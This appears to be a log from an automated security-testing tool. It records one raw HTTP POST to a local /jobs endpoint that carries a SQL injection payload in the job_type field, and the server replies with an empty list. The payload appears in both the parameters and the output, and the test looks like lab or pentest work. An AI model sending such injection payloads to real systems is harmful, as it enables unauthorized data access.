# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQefmZAum2WL8xiEFAagrbfZ0N

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /jobs HTTP/1.1
    Host: 127.0.0.1:8000
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Content-Type: application/json
    Content-Length: 42

    {"job_type": "\" OR \"type\" LIKE \"%"}
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:8000/jobs (https=false)
[info] request packet (265 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 39

{"job_type": "\" OR \"type\" LIKE \"%"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 168ns, connect: 183.117µs, server: 2.328902ms, total: 2.704763ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:265] saved to /home/djx/yakit-projects/temp/http-request-4135656079.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-1275079406.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:28:45 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
